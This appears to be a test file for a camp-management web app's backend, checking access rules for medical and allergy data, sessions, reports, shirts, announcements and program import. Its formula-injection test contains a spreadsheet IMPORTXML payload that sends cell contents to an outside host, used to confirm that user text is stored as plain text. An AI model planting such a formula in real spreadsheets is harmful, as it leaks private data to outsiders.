r=post({action:'medOpen',token:td,studentId:'1002',complaint:'ألم بطن',severity:'bad'});assert(!r.success,'invalid severity rejected');
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='med_urgent'&&a.count===1)&&!JSON.stringify(r).includes('صداع'),'leader alert shows a count only');
r=post({action:'medList',token:tl});assert(!r.success,'leader cannot list medical cases');
r=post({action:'medClose',token:td,id:mid});assert(!r.success&&r.code==='TREATMENT_REQUIRED','cannot close without treatment');
r=post({action:'medUpdate',token:td,id:mid,treatment:'خافض حرارة وراحة'});assert(r.success,'treatment saved');
r=post({action:'medUpdate',token:td,id:mid,treatment:'خافض حرارة وراحة',medication:'باراسيتامول 500 ملغ مرة واحدة'});assert(r.success,'diagnosis and medication saved');
r=post({action:'medList',token:td});{const x=r.cases.find(c=>c.id===mid);assert(x&&x.medication.includes('باراسيتامول')&&x.treatment==='خافض حرارة وراحة'&&x.doctor,'the list carries the medication and the doctor name');}
{const hd=book.MedicalCases.rows[0],iM=hd.indexOf('Medication');hd[iM]='Medication_x';const w=post({action:'medUpdate',token:td,id:mid,medication:'دواء آخر'});hd[iM]='Medication';assert(!w.success&&w.code==='NEEDS_SETUP','a missing Medication column is reported, never silently ignored');}
r=post({action:'medClose',token:td,id:mid});assert(r.success,'case closed');
r=post({action:'medClose',token:td,id:mid});assert(!r.success&&r.code==='NOT_OPEN','closed case cannot close again');
r=post({action:'medList',token:td});assert(r.success&&r.cases[0].status==='closed'&&r.cases[0].treatment==='خافض حرارة وراحة','doctor lists cases with details');
r=post({action:'medStats',token:tl});assert(r.success&&r.total===1&&r.closed===1&&r.urgent===1&&r.byTeam[0].count===1&&!JSON.stringify(r).includes('صداع')&&!JSON.stringify(r).includes('أحمد'),'stats are counts only');
r=post({action:'medRoster',token:td});assert(r.success&&r.roster.length>=4&&!JSON.stringify(r.roster).match(/phone|contact|"notes"/i)&&r.roster[0].id&&r.roster[0].name,'doctor roster for instant search: names only, no notes/phones');
r=post({action:'medRoster',token:ts});assert(!r.success,'only the doctor gets the roster');
r=post({action:'medOpen',token:td,studentId:'1002',complaint:'ألم بطن',treatment:'راحة',medication:'بنادول 5 مل',clientId:'d9'});assert(r.success&&!r.warning,'open with diagnosis+medication in ONE request');
r=post({action:'medList',token:td});assert(r.cases.find(c=>c.studentId==='1002'&&c.treatment==='راحة'&&c.medication==='بنادول 5 مل'),'both fields were saved');
r=post({action:'medClose',token:td,cref:'d9',treatment:'راحة تامة'});assert(r.success,'the phone closes a case by its own id (cref) before it knew the server id');
r=post({action:'medClose',token:td,cref:'d9',treatment:'x'});assert(!r.success&&r.code==='NOT_OPEN','a resent close is recognised (the phone treats it as done)');
r=post({action:'medList',token:td});assert(r.cases.find(c=>c.cref==='d9'&&c.status==='closed'),'the list gives the phone id back (to match its pending saves)');
r=post({action:'medStats',token:t1});assert(!r.success,'supervisor cannot read medical stats');
r=post({action:'nutritionSummary',token:t1});assert(!r.success,'supervisor cannot read nutrition');
r=post({action:'nutritionSummary',token:tn});
assert(r.success&&r.studentsTotal===4&&r.studentsPresent>=1&&r.supervisors>=1&&r.mealsToPrepare===r.studentsPresent+r.supervisors,'nutrition counts: students present + supervisors');
assert(r.allergies.length===2&&r.allergies.some(a=>a.name==='أحمد'&&a.allergy==='فول سوداني')&&!JSON.stringify(r).includes('ربو')&&!JSON.stringify(r).includes('سكري'),'nutrition sees FOOD allergies by name only, no medical notes');
r=post({action:'nutritionSummary',token:tl});assert(r.success&&!r.allergies&&r.studentsPresent>=1,'leader sees meal counts only (no allergy names)');
assert(['لا يوجد','لا','-','N/A','none',' لا توجد '].every(v=>run('realValue_('+JSON.stringify(v)+')')==='')&&run('realValue_("فول سوداني")')==='فول سوداني','"لا يوجد" and similar answers are not counted as an allergy');
r=post({action:'nutritionSummary',token:tn});assert(r.staffManual===false&&r.staff===r.supervisors&&r.ack===null&&r.mealsExpected===4+r.staff,'staff defaults to supervisor accounts; no ack yet');
r=post({action:'nutritionSetStaff',token:t1,count:30});assert(!r.success,'supervisor cannot set the staff count');
r=post({action:'nutritionSetStaff',token:tn,count:-2});assert(!r.success,'bad staff count rejected');
r=post({action:'nutritionSetStaff',token:tn,count:30});assert(r.success&&r.staff===30,'nutrition sets the staff count by hand');
r=post({action:'nutritionSummary',token:tl});assert(r.staff===30&&r.staffManual===true&&r.mealsToPrepare===r.studentsPresent+30&&r.mealsExpected===34,'everyone sees the typed staff number in the meals');
// staff per day: a day keeps the latest earlier number; meals come from the program; where the others are is shown beside the count
{let q=post({action:'nutritionSetStaff',token:tn,count:35,day:'2026-12-31'});assert(q.success,'staff for one day');
 q=post({action:'nutritionSetStaff',token:tn,count:36,day:'bad'});assert(!q.success,'a bad day is refused');
 q=post({action:'nutritionSummary',token:tn,day:'2026-12-31'});assert(q.staff===35&&q.staffDay===true,'that day has its own number');
 q=post({action:'nutritionSummary',token:tn,day:'2027-01-01'});assert(q.staff===35&&q.staffDay===false,'the next day keeps the latest earlier number (not set for itself)');
 q=post({action:'nutritionSummary',token:tn,day:'2026-12-30'});assert(q.staff===30,'an earlier day uses the general number');
 post({action:'nutritionSetStaff',token:tn,count:40,day:'2027-01-01'});q=post({action:'nutritionSummary',token:tn,day:'2027-01-01'});assert(q.staff===40&&q.staffDay===true,'a day can change it');
 post({action:'programImport',token:T,rows:[{date:'2026-12-31',from:'07:00',to:'08:00',title:'وجبة الإفطار',type:'وجبة'},{date:'2026-12-31',from:'12:00',to:'13:00',title:'صلاة + راحة + وجبة الغداء',type:'وجبة'},{date:'2026-12-31',from:'13:00',to:'14:00',title:'الغداء',type:'وجبة'},{date:'2026-12-31',from:'20:00',title:'راحة + وجبة العشاء',type:'وجبة'},{date:'2026-12-31',from:'10:00',to:'11:00',title:'نشاط',type:'فعالية'},{date:'2027-01-01',from:'07:00',title:'وجبة الإفطار',type:'وجبة'},{date:'2027-01-05',from:'07:00',title:'وجبة الإفطار',type:'وجبة'}]});
 q=post({action:'nutritionSummary',token:tn,day:'2026-12-31'});assert(q.meals.map(m=>m.date+' '+m.from+' '+m.name).join('|')==='2026-12-31 07:00 الإفطار|2026-12-31 13:00 الغداء|2026-12-31 20:00 العشاء|2027-01-01 07:00 الإفطار','meals: today and tomorrow only, one per kind (the latest lunch time), no activities');
 assert(q.awaiting+q.onTrip+q.gone<=q.studentsTotal&&typeof q.onTrip==='number'&&q.serverTime,'the counts of the others are there');
 book.Program.rows.length=1;if(book.ProgramArchive)book.ProgramArchive.rows.length=1;delete cache.program_v1;}
r=post({action:'nutritionAck',token:tl});assert(!r.success,'leader cannot confirm the nutrition list');
r=post({action:'nutritionAck',token:tn});assert(r.success&&r.ack.current,'nutrition confirms receiving the allergy list');
r=post({action:'nutritionSummary',token:tl});assert(r.ack&&r.ack.current&&r.ack.by==='تغذية'&&!r.allergies,'leader sees WHO confirmed and when, never the names');

for(const a of ['roster','lookup','printList','leaderSummary','history','custodySummary']){const rr=JSON.stringify(post({action:a,token:T,q:'أحمد',studentId:'1001'}));assert(!rr.includes('ربو')&&!rr.includes('سكري')&&!rr.includes('فول سوداني'),'no medical/allergy data leaks via '+a);}
// ---- offline queue safety: every rejection has a code, so the phone knows "rejected" from "try again"
{const tk=post({action:'login',username:'sup1',password:'p1-12345'}).token;
assert(post({action:'scan',token:tk,studentId:'1001',op:'fly'}).code==='BAD_REQUEST','bad scan op has a code');
assert(post({action:'bag',token:tk,studentId:'1001',mode:'x',count:1}).code==='BAD_REQUEST','bad bag mode has a code');
assert(post({action:'bag',token:tk,studentId:'1001',mode:'load',count:-3}).code==='BAD_REQUEST','bad bag count has a code');
assert(post({action:'createCase',token:tk,type:'other',text:'x'}).code==='BAD_REQUEST','too-short report has a code');}
// ---- sessions: 12 h login; idle limit 2 h for normal accounts, 30 min for sensitive ones (medical, custody, manage, support, admin)
{const decode=t=>JSON.parse(Buffer.from(t.split('.')[1],'base64url').toString());
 const mkU=(u,perms)=>post({action:'createUser',token:T,username:u,password:'ps-12345',fullName:u,role:'supervisor',permissions:perms,assignedBus:'1',committees:[]});
 mkU('sess_op',['checkin']);mkU('sess_med',['medical']);mkU('sess_cus',['custody']);
 const tOp=post({action:'login',username:'sess_op',password:'ps-12345'}).token,tMed=post({action:'login',username:'sess_med',password:'ps-12345'}).token,tCus=post({action:'login',username:'sess_cus',password:'ps-12345'}).token;
 const pl=decode(tOp);assert(Math.abs((pl.exp-pl.iat)-12*3600e3)<5000,'token lasts 12 hours');
 const idle=(u,minAgo)=>{const row=book.Users.rows.find(r=>String(r[0]).toLowerCase()===u);const h=book.Users.rows[0];row[h.indexOf('LastActivityAt')]=new Date(Date.now()-minAgo*60000);for(const k of Object.keys(cache))delete cache[k];};
 idle('sess_op',90);assert(post({action:'roster',token:tOp}).success,'normal account idle 90 min is still signed in');
 idle('sess_op',130);assert(post({action:'roster',token:tOp}).code==='IDLE_TIMEOUT','normal account idle 130 min is signed out');
 idle('sess_med',40);assert(post({action:'medList',token:tMed}).code==='IDLE_TIMEOUT','medical account idle 40 min is signed out');
 idle('sess_med',20);assert(post({action:'medList',token:tMed}).success,'medical account idle 20 min is still signed in');
 idle('sess_cus',40);assert(post({action:'withdrawList',token:tCus}).code==='IDLE_TIMEOUT','custody account idle 40 min is signed out');
 idle('admin',40);assert(/IDLE_TIMEOUT/.test(post({action:'listUsers',token:T}).error),'admin idle 40 min is signed out');
 const tA=post({action:'login',username:'Admin',password:'pw-12345'});assert(tA.success&&post({action:'listUsers',token:tA.token}).success,'after being idle, signing in again works immediately (no stale-cache rejection)');
 post({action:'setUserActive',token:tA.token,targetUsername:'sess_op',active:false});assert(post({action:'roster',token:tOp}).code==='ACCOUNT_DISABLED','a disabled account is cut off immediately, whatever the session length');}
// ---- verification round: supervisor confirms who is really on the bus; leader is alerted to gaps
{const tk=post({action:'login',username:'sup2',password:'p2-12345'}).token;
 const rost=post({action:'roster',token:tk}).students.filter(s=>s.state==='boarded').map(s=>s.id);
 assert(rost.length>=1,'precondition: someone is boarded on bus 2');
 let q=post({action:'roundSave',token:tk,phase:'depart',absent:[],clientId:'rd1'});assert(q.success&&q.matched===true&&q.absent===0&&q.total===rost.length,'round with nobody missing: matched');
 q=post({action:'roundSave',token:tk,phase:'depart',absent:[],clientId:'rd1'});assert(q.success&&q.repeated,'same round sent twice is stored once');
 q=post({action:'roundSave',token:tk,phase:'depart',absent:[rost[0],'9999','not-on-bus'],clientId:'rd2'});assert(q.success&&q.absent===1&&q.checked===rost.length-1&&q.matched===false,'only real boarded students count as absent (unknown ids ignored)');
 q=post({action:'roundSave',token:tk,phase:'fly',absent:[],clientId:'rd3'});assert(q.success&&q.phase==='depart','unknown phase falls back to depart');
 q=post({action:'roundSave',token:tl,phase:'depart',absent:[]});assert(!q.success,'leader cannot record a round');
 post({action:'roundSave',token:tk,phase:'depart',absent:[rost[0]],clientId:'rd4'});
 let la=post({action:'leaderAll',token:tl});assert(la.extra.rounds['2']&&la.extra.rounds['2'].absent===1&&la.extra.rounds['2'].phase==='depart','leader sees the latest round of the bus');
 assert(la.summary.alerts.some(a=>a.type==='round_gap'&&a.bus==='2'&&a.count===1&&a.level==='bad'),'leader gets a red alert when a round finds someone missing');
 post({action:'roundSave',token:tk,phase:'depart',absent:[],clientId:'rd5'});la=post({action:'leaderAll',token:tl});assert(!la.summary.alerts.some(a=>a.type==='round_gap'),'alert disappears after a clean round');
 assert(post({action:'roster',token:tk}).lastRound===null,'the roster no longer reads the Rounds tab (the round check is switched off on the supervisor screen; the leader still sees rounds)');
 assert(!JSON.stringify(la).includes('9999000'),'no phone numbers in the round data');
 assert(book.AuditLog.rows.some(x=>x[2]==='ROUND_SAVED'),'audit: rounds');}
// ---- password length: at least 8 (old shorter passwords keep working until changed)
{let q=post({action:'createUser',token:T,username:'short7',password:'abc1234',fullName:'قصيرة',role:'supervisor',permissions:['checkin'],committees:[]});assert(!q.success&&q.code==='WEAK_PASSWORD','7-character password rejected');
q=post({action:'createUser',token:T,username:'len8',password:'abcd1234',fullName:'ثمانية',role:'supervisor',permissions:['checkin'],committees:[]});assert(q.success,'8-character password accepted');
q=post({action:'resetPassword',token:T,targetUsername:'len8',newPassword:'1234567'});assert(!q.success&&q.code==='WEAK_PASSWORD','reset to 7 characters rejected');}
// ---- privilege escalation: a non-admin manager cannot become (or take over) an admin
{post({action:'createUser',token:T,username:'mgr1',password:'pm-12345',fullName:'مدير مستخدمين',role:'supervisor',permissions:['manage'],committees:[]});
const tm1=post({action:'login',username:'mgr1',password:'pm-12345'}).token;
let q=post({action:'createUser',token:tm1,username:'evil1',password:'pe-12345',fullName:'x',role:'admin',committees:[]});assert(!q.success&&q.code==='ADMIN_ONLY','manager cannot create an admin account');
q=post({action:'createUser',token:tm1,username:'evil2',password:'pe-12345',fullName:'x',role:'supervisor',permissions:['*'],committees:[]});assert(!q.success&&q.code==='ADMIN_ONLY','manager cannot create a "*" account');
q=post({action:'resetPassword',token:tm1,targetUsername:'Admin',newPassword:'hacked-123'});assert(!q.success&&q.code==='ADMIN_ONLY','manager cannot reset the admin password');
assert(post({action:'login',username:'Admin',password:'pw-12345'}).success,'admin password unchanged');
q=post({action:'createUser',token:tm1,username:'okuser',password:'po-12345',fullName:'عادي',role:'supervisor',permissions:['checkin'],assignedBus:'1',committees:[]});assert(q.success,'manager still creates normal users');
q=post({action:'resetPassword',token:tm1,targetUsername:'okuser',newPassword:'po-99999'});assert(q.success,'manager still resets normal users');
q=post({action:'createUser',token:T,username:'admin2',password:'pa-12345',fullName:'مدير ثانٍ',role:'admin',committees:[]});assert(q.success,'the admin can still create an admin');}
// ---- formula injection: every user-typed text is stored as plain text, never as a formula
{FORMULAS.length=0;const F='=IMPORTXML("http://x/?"&A1,"//a")',tk=post({action:'login',username:'sup1',password:'p1-12345'}).token;
post({action:'createCase',token:tk,type:'other',text:F,studentId:'@x',clientId:'+cid1'});
post({action:'scan',token:tk,studentId:'1002',op:'board',method:'-m',notes:F,clientId:'=c2'});post({action:'scan',token:tk,studentId:'1002',op:'undo',clientId:'=c3'});
post({action:'withdrawStart',token:T,studentId:'2002',guardian:F,reason:F,clientId:'=w9'});post({action:'withdrawCancel',token:T,id:(post({action:'withdrawList',token:T}).open||[]).map(w=>w.id)[0]});
post({action:'annSave',token:T,title:F,body:F,kind:'announce',audience:'public',clientId:'=a9'});
post({action:'resSave',token:T,competition:F,team:F,points:1,clientId:'=r9'});
post({action:'createUser',token:T,username:'inj1',password:'pi-12345',fullName:F,role:'supervisor',permissions:['checkin'],assignedBus:'1',committees:[]});
assert(post({action:'createUser',token:T,username:'inj2',password:'pi-12345',fullName:'x',role:'supervisor',permissions:['checkin'],assignedBus:'=1',committees:[]}).success===false,'a bus written as a formula is refused (not a bus of the sheet)');
post({action:'updateUserProfile',token:T,targetUsername:'inj1',fullName:F,phone:'+968+1'});
post({action:'shirtStockSet',token:T,size:'=X',total:1});
assert(FORMULAS.length===0,'no user text is ever written as a formula ('+FORMULAS.length+' found: '+FORMULAS.slice(0,3).join(' | ')+')');
const rcase=book.Cases.rows.find(r=>r[5]===F);assert(!!rcase&&rcase[4]==='@x','text is kept exactly as typed (read back without the protective apostrophe)');
assert(book.Users.rows.some(r=>r.includes(F)),'names with = are stored as text');
assert(run('cellSafe_(5)')===5&&run('cellSafe_("محمد")')==='محمد'&&run('cellSafe_("-")')==="'-",'numbers and normal text are untouched');}
// ---- shirts: sizes from registration, stock per size, one shirt per person, undo
book.Bus.rows[0].push('Shirt size');['M','L','M','xl'].forEach((v,i)=>book.Bus.rows[i+1][book.Bus.rows[0].length-1]=v);
for(const k of Object.keys(cache))delete cache[k];
book.Staff.rows.push(['أستاذ تجريبي','L','مشرف'],['أستاذ ثانٍ','',''],['أستاذ ثالث','M','']);
post({action:'createUser',token:T,username:'shirt1',password:'p5-12345',fullName:'مسؤول القمصان',role:'supervisor',permissions:['shirts'],committees:[]});
const tsh=post({action:'login',username:'shirt1',password:'p5-12345'}).token;
r=post({action:'shirtStock',token:t1});assert(!r.success,'supervisor cannot open the shirts screen');
r=post({action:'shirtStockSet',token:tsh,size:'M',total:3});assert(r.success,'stock typed for M');
r=post({action:'shirtStockSet',token:tsh,size:'l',total:1,lowAt:1});assert(r.success,'size is normalised (l -> L)');
r=post({action:'shirtStockSet',token:tsh,size:'M',total:-1});assert(!r.success,'bad stock rejected');
r=post({action:'shirtStock',token:tsh});const M=r.table.find(x=>x.size==='M'),X=r.table.find(x=>x.size==='XL');
assert(M.total===3&&M.demand===3&&M.given===0&&M.remaining===3&&M.status==='ok','table: M stock 3, demand 3 (2 students + 1 staff)');
assert(X&&X.total===0&&X.demand===1&&X.status==='nostock','size with demand but no stock is flagged');
assert(r.summary.students===4&&r.summary.staff===3&&r.summary.noSize===1,'summary counts students/staff and people without size');
assert(r.staff.length===3&&r.staff.every(x=>typeof x.given==='boolean')&&r.staff.some(x=>x.size==='M'),'the staff list is there, each with the size he chose');
assert(!!r.common.size&&r.common.count>=1&&Array.isArray(r.exceptions)&&r.exceptions.every(x=>x.size!==r.common.size),'students: the common size, and only the others are listed as exceptions');
assert(X.short===0||X.total===0,'no shortage figure for a size with no stock');
assert(M.studentsPending+M.staffPending===M.demand&&M.studentsPending===2&&M.staffPending===1,'demand split: students still waiting for the size and staff still waiting (what staff may take without starving the students)');
{const q0=post({action:'shirtAddStaff',token:t1,name:'أستاذ جديد',size:'m'});assert(!q0.success,'a supervisor cannot add staff');
 let q=post({action:'shirtAddStaff',token:tsh,name:'أستاذ جديد',size:'m'});assert(q.success,'staff added from the screen');
 q=post({action:'shirtAddStaff',token:tsh,name:'أستاذ جديد',size:'L'});assert(!q.success&&q.code==='DUPLICATE','the same name twice is refused');
 q=post({action:'shirtAddStaff',token:tsh,name:'x',size:'M'});assert(!q.success,'a one-letter name is refused');
 q=post({action:'shirtStock',token:tsh});assert(q.staff.length===4&&q.staff.find(x=>x.name==='أستاذ جديد').size==='M','the new person is in the list with a normalised size');
 book.Staff.rows.pop();}
r=post({action:'shirtFind',token:tsh,q:'أحمد'});assert(r.results.length===1&&r.results[0].size==='M'&&r.results[0].given===false&&!JSON.stringify(r).includes('9999000'),'find student: size shown, no phone');
r=post({action:'shirtFind',token:tsh,q:'أستاذ'});assert(r.results.length===3&&r.results.every(x=>x.kind==='staff'),'find staff by name');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'1001',clientId:'sg1'});assert(r.success&&r.size==='M'&&r.remaining===2,'give registered size, stock goes down');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'1001',clientId:'sg1'});assert(r.success&&r.repeated,'retry with same clientId is idempotent');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'1001'});assert(!r.success&&r.code==='ALREADY_GIVEN'&&r.givenBy==='shirt1','second shirt for the same student blocked');
r=post({action:'shirtGive',token:tsh,kind:'staff',id:'ST3'});assert(!r.success&&r.code==='NO_SIZE','person without size must pick one');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'2002'});assert(!r.success&&r.code==='NO_STOCK_ROW','size without stock row is refused');
r=post({action:'shirtGive',token:tsh,kind:'staff',id:'ST2',size:'L'});assert(r.success&&r.remaining===0,'staff shirt (size taken from the staff list)');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'1002',size:'L'});assert(!r.success&&r.code==='OUT_OF_STOCK','out of stock blocked');
r=post({action:'shirtGive',token:tsh,kind:'student',id:'1002',size:'M'});assert(r.success&&r.changedSize===true&&r.remaining===1,'a different size can be chosen when needed');
r=post({action:'shirtUndo',token:tsh,kind:'student',id:'1002'});assert(r.success,'undo a hand-over');
r=post({action:'shirtStock',token:tsh});assert(r.table.find(x=>x.size==='M').given===1&&r.summary.studentsGiven===1&&r.summary.staffGiven===1,'undo returns the shirt to stock; counters correct');
r=post({action:'shirtUndo',token:tsh,kind:'student',id:'1002'});assert(!r.success&&r.code==='NOT_GIVEN','cannot undo twice');
assert(book.AuditLog.rows.some(x=>x[2]==='SHIRT_GIVEN')&&book.AuditLog.rows.some(x=>x[2]==='SHIRT_UNDONE'),'audit: shirts');
// ---- reports (secretariat only; no phones; audited)
{post({action:'createUser',token:T,username:'secr',password:'pr-12345',fullName:'السكرتارية',role:'supervisor',permissions:['reports'],committees:[]});
 const trp=post({action:'login',username:'secr',password:'pr-12345'}).token;
 for(const [nm,tk] of [['supervisor',t1],['leader',tl],['doctor',td],['nutrition',tn]]){assert(!post({action:'reportData',token:tk,report:'busAttendance'}).success,nm+' cannot open reports');assert(!post({action:'reportOptions',token:tk}).success,nm+' cannot read report options');}
 let r=post({action:'reportOptions',token:trp});assert(r.success&&r.reports.length>=8&&r.buses.includes('1')&&r.teams.length>0,'secretariat gets the report list and filter options');
 r=post({action:'reportData',token:trp,report:'nope'});assert(!r.success&&r.code==='BAD_REQUEST','unknown report rejected');
 r=post({action:'reportData',token:trp,report:'busAttendance',filters:{bus:'1'}});assert(r.success&&r.kind==='table'&&r.rows.length>0&&r.rows.every(x=>x.bus==='1')&&r.columns.length>=6,'attendance sheet filtered by bus');
 const all=post({action:'reportData',token:trp,report:'busAttendance'});assert(all.rows.length===4,'attendance sheet: all students');
 r=post({action:'reportData',token:trp,report:'busAttendance',filters:{status:'boarded'}});assert(r.rows.every(x=>x.state==='صعد')&&r.rows.length>=1,'attendance filter: boarded only');
 r=post({action:'reportData',token:trp,report:'boardingSummary',filters:{groupBy:'team'}});assert(r.success&&r.rows.length>=2&&r.totalRow.total===4&&r.rows.reduce((a,x)=>a+x.total,0)===4,'boarding summary by team adds up to the total');
 r=post({action:'reportData',token:trp,report:'exits'});assert(r.success&&r.confidential===true&&Array.isArray(r.rows),'exits report is marked confidential');
 r=post({action:'reportData',token:trp,report:'shirtsStock'});assert(r.success&&r.totalRow.size==='الإجمالي'&&r.rows.length>=1,'shirts stock report with totals');
 r=post({action:'reportData',token:trp,report:'shirtsPending'});assert(r.success&&r.rows.length>=1,'shirts pending report');
 r=post({action:'reportData',token:trp,report:'results'});assert(r.success,'results report');
 r=post({action:'reportData',token:trp,report:'teamRanking'});assert(r.success&&(r.rows.length===0||r.rows[0].rank===1),'team ranking');
 r=post({action:'reportData',token:trp,report:'campSummary'});assert(r.success&&r.kind==='summary'&&r.sections.length>=5&&r.sections[0].kpis[0].value===4,'camp summary has sections and the right total');
 for(const rep of ['busAttendance','boardingSummary','exits','shirtsStock','shirtsPending','results','teamRanking','campSummary']){const j=JSON.stringify(post({action:'reportData',token:trp,report:rep}));assert(!/9999000|Contact|PasswordHash|\"Salt\"|ربو|سكري/.test(j),'no phone, hash or medical notes in report: '+rep);}
 assert(book.AuditLog.rows.filter(x=>x[2]==='REPORT_RUN').length>=10,'every report run is in the audit log');
 r=post({action:'reportData',token:trp,report:'studentSheet'});assert(r.success&&r.rows.length===4&&['state','exit','size','shirt'].every(k=>r.columns.some(c=>c.key===k)),'unified sheet: all groups by default');
 r=post({action:'reportData',token:trp,report:'studentSheet',filters:{groups:['att','shirt'],bus:'1'}});assert(r.success&&r.rows.every(x=>x.bus==='1')&&r.columns.some(c=>c.key==='shirt')&&!r.columns.some(c=>c.key==='exit'),'unified sheet: chosen groups + bus filter');
 r=post({action:'reportData',token:trp,report:'studentSheet',filters:{groups:['att','hack']}});assert(r.success&&!r.columns.some(c=>c.key==='hack'),'unknown group ignored');
 assert(!/فول|حساسية|ربو|9999000/.test(JSON.stringify(post({action:'reportData',token:trp,report:'studentSheet'}))),'unified sheet has no allergy, medical or phone data');
 r=post({action:'reportData',token:T,report:'campSummary'});assert(r.success,'admin can open reports');}
// ---- enable/disable accounts from the app
post({action:'createUser',token:T,username:'tmp1',password:'p9-12345',fullName:'مؤقت',role:'supervisor',permissions:['checkin'],assignedBus:'1',committees:[]});
let tt=post({action:'login',username:'tmp1',password:'p9-12345'}).token;
r=post({action:'setUserActive',token:tt,targetUsername:'sup1',active:false});assert(!r.success,'supervisor cannot disable accounts');
r=post({action:'setUserActive',token:T,targetUsername:'tmp1',active:false});assert(r.success,'admin disables an account');
r=post({action:'busState',token:tt});assert(!r.success&&r.code==='ACCOUNT_DISABLED','disabled account is cut off on its very next request');
r=post({action:'login',username:'tmp1',password:'p9-12345'});assert(!r.success,'disabled account cannot log in');
r=post({action:'setUserActive',token:T,targetUsername:'tmp1',active:true});assert(r.success,'admin re-enables it');
r=post({action:'login',username:'tmp1',password:'p9-12345'});assert(r.success,'re-enabled account can log in again');
r=post({action:'setUserActive',token:T,targetUsername:'Admin',active:false});assert(!r.success,'admin cannot disable themselves');
r=post({action:'setUserActive',token:T,targetUsername:'tmp1',active:'no'});assert(!r.success,'invalid value rejected');
assert(book.AuditLog.rows.some(x=>x[2]==='USER_DISABLED'&&x[3]==='tmp1'),'audit: account disabled');
// ---- media: announcements, results, public feed
post({action:'createUser',token:T,username:'med',password:'pa-12345',fullName:'إعلامي',role:'media',permissions:['announce','results'],committees:[]});
const tm=post({action:'login',username:'med',password:'pa-12345'}).token;
post({action:'createUser',token:T,username:'ver',password:'pb-12345',fullName:'محقق',role:'verifier',permissions:['verify'],committees:[]});
const tv=post({action:'login',username:'ver',password:'pb-12345'}).token;
r=post({action:'mediaList',token:t1});assert(!r.success,'supervisor cannot open media');
r=post({action:'annSave',token:t1,title:'مرحباً بكم'});assert(!r.success,'supervisor cannot create announcements');
r=post({action:'annSave',token:tm,title:'م',body:''});assert(!r.success,'short title rejected');
r=post({action:'annSave',token:tm,title:'فعالية',kind:'event'});assert(!r.success,'event needs a date');
r=post({action:'annSave',token:tm,title:'تعليمات للمشرفين',body:'الكل في الباص 6:00',audience:'staff',clientId:'a1'});assert(r.success,'staff announcement drafted');const a1=r.id;
r=post({action:'annSave',token:tm,title:'تعليمات للمشرفين',body:'x',audience:'staff',clientId:'a1'});assert(r.repeated&&r.id===a1,'announcement retry idempotent');
r=post({action:'annSave',token:tm,title:'حفل الافتتاح',body:'في الساحة',kind:'event',startsAt:'2026-12-28T18:00:00Z',audience:'public',pinned:true});assert(r.success,'public event drafted');const a2=r.id;
r=post({action:'bulletin',token:t1});assert(r.success&&r.items.length===0,'drafts are not in the bulletin');
r=post({action:'annStatus',token:tm,id:a1,status:'published'});assert(r.success,'staff announcement published');
r=post({action:'annStatus',token:tm,id:a2,status:'published'});assert(r.success,'public event published');
r=post({action:'bulletin',token:t1});assert(r.success&&r.items.length===2&&r.items[0].id===a2,'bulletin: pinned first, both audiences visible to staff');
r=post({action:'bulletin',token:'bad'});assert(!r.success,'bulletin needs a login');
r=post({action:'feed',key:'anything'});assert(!r.success,'feed disabled until a key exists');
const fk=run('ADMIN_createFeedKey')();
r=post({action:'feed',key:'wrong'+fk});assert(!r.success,'feed rejects a wrong key');
r=post({action:'feed',key:fk});assert(r.success&&r.announcements.length===1&&r.announcements[0].title==='حفل الافتتاح'&&!JSON.stringify(r).includes('تعليمات للمشرفين'),'feed shows ONLY published public items');
assert(r.campStart==='2026-12-30'&&!!r.serverTime,'feed carries camp start + server time');
// ---- camp program from the Excel file: checked row by row, written in one go, the old one archived, served to the screen
{const P=[{date:'2026-12-31',from:'10:00',to:'11:45',group:'(7-9) أ',title:'نشاط رياضي',place:'ملعب 3 و4',type:'فعالية'},{date:'2026-12-31',from:'10:00',to:'11:45',group:'(7-9) ب',title:'نشاط ديني وثقافي',place:'خيمة الفعاليات 1',type:'فعالية'},{date:'2026-12-31',from:'12:00',to:'13:00',group:'جميع الموجودين',title:'برنامج الصلاة',place:'خيمة الفعاليات',type:'صلاة'},{date:'2026-12-30',from:'22:15',to:'',group:'',title:'إغلاق الأنوار',type:'راحة'}];
 let q=post({action:'programImport',token:t1,rows:P});assert(!q.success,'only the media committee imports the program');
 q=post({action:'programImport',token:tm,rows:P.concat([{date:'31/12/2026',from:'9',title:'x'}])});assert(!q.success&&q.code==='BAD_ROWS'&&q.rows.join()==='5'&&!(book.Program&&book.Program.rows.length>1),'a wrong row stops the whole import, and says which row');
 q=post({action:'programImport',token:tm,rows:P});assert(q.success&&q.rows===4,'program imported');
 q=post({action:'programImport',token:tm,rows:P.slice(0,2)});assert(q.success&&book.ProgramArchive.rows.length===5,'a new import archives the previous program');
 assert(book.Program.rows.slice(3).every(r=>r.every(c=>c===''||c===undefined)),'the rows of the longer old program are blanked');
 q=post({action:'programImport',token:tm,rows:P});
 const f=post({action:'feed',key:fk});assert(f.program.length===4&&f.program[0].date==='2026-12-30'&&f.program[0].to===''&&f.program[1].from==='10:00'&&f.program[1].group==='(7-9) أ'&&f.program[3].type==='صلاة','the screen feed carries the program, sorted by time');
 assert(post({action:'programList',token:tm}).program.length===4,'the committee reads it back');}
r=post({action:'resSave',token:tm,competition:'كرة القدم',team:'الأزرق',place:1,points:30});assert(r.success,'result entered');const r1=r.id;
r=post({action:'resSave',token:tm,competition:'كرة القدم',team:'الأحمر',place:2,points:20});const r2=r.id;
r=post({action:'resSave',token:tm,competition:'كرة القدم',team:'الأخضر'});assert(!r.success,'place or points required');
r=post({action:'resSave',token:tm,competition:'كرة القدم',team:'x',place:0});assert(!r.success,'bad place rejected');
r=post({action:'resStatus',token:tm,ids:[r1,r2],status:'published'});assert(!r.success&&r.code==='NEEDS_VERIFY','entering results is not enough to publish them');
r=post({action:'feed',key:fk});assert(r.results.length===0,'unverified results are not public');
r=post({action:'resStatus',token:tv,ids:[r2,r1],status:'published'});assert(r.success&&r.changed===2,'verifier publishes results');
r=post({action:'feed',key:fk});assert(r.results.length===1&&r.results[0].rows[0].team==='الأزرق'&&r.results[0].rows[1].team==='الأحمر','feed results ordered by place');
r=post({action:'resStatus',token:tv,id:r2,status:'archived'});r=post({action:'feed',key:fk});assert(r.results[0].rows.length===1,'archived result leaves the feed');
